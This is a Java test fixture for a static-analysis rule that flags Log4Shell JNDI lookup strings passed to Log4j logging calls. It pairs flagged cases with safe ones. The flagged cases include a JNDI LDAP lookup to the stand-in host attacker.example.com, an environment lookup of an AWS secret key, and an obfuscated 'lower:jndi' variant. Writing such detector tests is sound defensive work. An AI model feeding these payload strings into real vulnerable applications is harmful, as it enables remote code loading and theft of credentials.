package logging;

import org.apache.logging.log4j.LogManager;
import org.apache.logging.log4j.Logger;

public class Log4shellJndiLookupString {

    private static final Logger LOG = LogManager.getLogger(Log4shellJndiLookupString.class);

    public void jndiProbe() {
        // ruleid: vygl.java.logging.log4shell-jndi-lookup-string
        LOG.info("${jndi:ldap://attacker.example.com/a}");
    }

    public void envLeak() {
        // ruleid: vygl.java.logging.log4shell-jndi-lookup-string
        String payload = "${env:AWS_SECRET_ACCESS_KEY}";
        LOG.info(payload);
    }

    public void obfuscatedLookup() {
        // ruleid: vygl.java.logging.log4shell-jndi-lookup-string
        LOG.warn("${lower:jndi}://evil");
    }

    public void safePlainText() {
        // ok: vygl.java.logging.log4shell-jndi-lookup-string
        LOG.info("User balance updated");
    }

    public void safeLiteralDollar() {
        // ok: vygl.java.logging.log4shell-jndi-lookup-string
        LOG.info("Price is $5.00 for item");
    }
}
